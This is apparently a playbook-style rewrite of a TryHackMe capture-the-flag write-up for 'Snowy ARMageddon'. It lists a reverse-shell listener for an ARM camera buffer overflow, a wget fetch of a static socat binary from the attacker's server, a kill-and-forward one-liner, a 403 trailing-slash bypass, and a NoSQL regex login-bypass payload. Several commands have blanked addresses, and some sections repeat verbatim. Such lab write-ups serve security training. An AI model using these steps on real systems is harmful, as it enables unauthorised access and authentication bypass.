# Snowy ARMageddon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E10BDC38F016F4B`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/AdventOfCyber'23-2-snowy-armageddon.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-2-snowy-armageddon.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Advent of Cyber '23 — Side Quest 2. An emulated ARM IP camera, a buffer overflow, port forwarding with static socat, and NoSQL injection against MongoDB. Objectives: Exploit the camera firmware and retrieve the on-screen flag Port-forward to the internal web app and obtain yetikey2.txt

## Concept

Advent of Cyber '23 — Side Quest 2. An emulated ARM IP camera, a buffer overflow, port forwarding with static socat, and NoSQL injection against MongoDB. Objectives: Exploit the camera firmware and retrieve the on-screen flag Port-forward to the internal web app and obtain yetikey2.txt

## Objective

Reproduce the documented solution for Snowy ARMageddon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Flag 1 — ARM buffer overflow → reverse shell
- Camera credentials
- ARM socat port forward

## Tools

nmap, ffuf, dirb, burpsuite, wget, netcat, socat, python

## Phases

### analysis: Nmap

Typical open ports: Port 50628 may close if scanned too aggressively (-sT full connect). Keep recon lightweight.

```bash
nmap -sS -p- 
nmap -sV -sC -p 22,23,8080,50628
```

### flag_recovery: Flag 1 — ARM buffer overflow → reverse shell

The camera login is vulnerable to BOF. Payload includes ARM shellcode connecting back to your listener. Critical points: Target is an emulated ARM system (verify via /proc/cpuinfo after shell) Shellcode encodes listener IP — watch bad characters: 0x0a (newline) — avoid literal 10 in IP octets (use 8+2 arithmetic) 0x00 (null byte) You receive a root shell on the camera emulator.

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — run adapted exploit script
python3 exploit.py
```

### analysis: Camera credentials

→ Web interface credentials for the camera. Log in at http://:50628/, click Enter — video feed shows Frosteau's desk with the flag on screen.

```bash
cat /var/etc/umconfig.txt
```

**Expected:** shows Frosteau's desk with the flag on screen.

### analysis: ARM socat port forward

socat is not installed — use a static ARM binary: Port 50628 is held by webs (camera process). Replace it with forwarding: webs may restart — run kill and socat quickly in one line. Now http://:50628/ reaches the internal PHP app.

```bash
# Attacker — serve binary
python3 -m http.server 8000

# Target (reverse shell)
wget http://:8000/socat-armel-static
chmod +x socat-armel-static
```

### analysis: ARM socat port forward (command 2)

socat is not installed — use a static ARM binary: Port 50628 is held by webs (camera process). Replace it with forwarding: webs may restart — run kill and socat quickly in one line. Now http://:50628/ reaches the internal PHP app.

```bash
./netstat-armel-static -tulpen   # find webs PID
kill ; ./socat-armel-static tcp-listen:50628,fork,reuseaddr tcp:10.10.x.x:8080
```

### exploitation: Web enumeration — 403 bypass

Most paths return 403. Trailing slash after .php bypasses it: Headers indicate PHP 8.1.26 and MongoDB (leaf logo).

```bash
/login.php/123   → 200 OK
/index.php/
/logout.php/
```

**Expected:** return 403.

### exploitation: Web enumeration — 403 bypass (command 2)

Most paths return 403. Trailing slash after .php bypasses it: Headers indicate PHP 8.1.26 and MongoDB (leaf logo).

```bash
ffuf -u http://:50628/FUZZ/ -w /usr/share/wordlists/dirb/common.txt -fs 933
```

**Expected:** return 403.

### exploitation: NoSQL injection — authentication bypass

Intercept login POST in Burp: MongoDB + PHP accepts array syntax: username[$regex]=... Bypass payload: → 302 redirect + PHPSESSID cookie. Visit /index.php/ with the cookie → Frosteau's CyberPolice dashboard displays yetikey2.txt. Optional: enumerate users with a NoSQL fuzzer script against the login endpoint.

Documented artifact:
POST /login.php/123 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=<REDACTED_SECRET>

### exploitation: NoSQL injection — authentication bypass (command 2)

Intercept login POST in Burp: MongoDB + PHP accepts array syntax: username[$regex]=... Bypass payload: → 302 redirect + PHPSESSID cookie. Visit /index.php/ with the cookie → Frosteau's CyberPolice dashboard displays yetikey2.txt. Optional: enumerate users with a NoSQL fuzzer script against the login endpoint.

Documented artifact:
username[$regex]=Frosteau&password[$regex]=.*

## Lessons Learned

- Side quest combining embedded ARM exploitation, tunneling, and modern NoSQL web attacks.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/AdventOfCyber'23-2-snowy-armageddon.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-2-snowy-armageddon.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
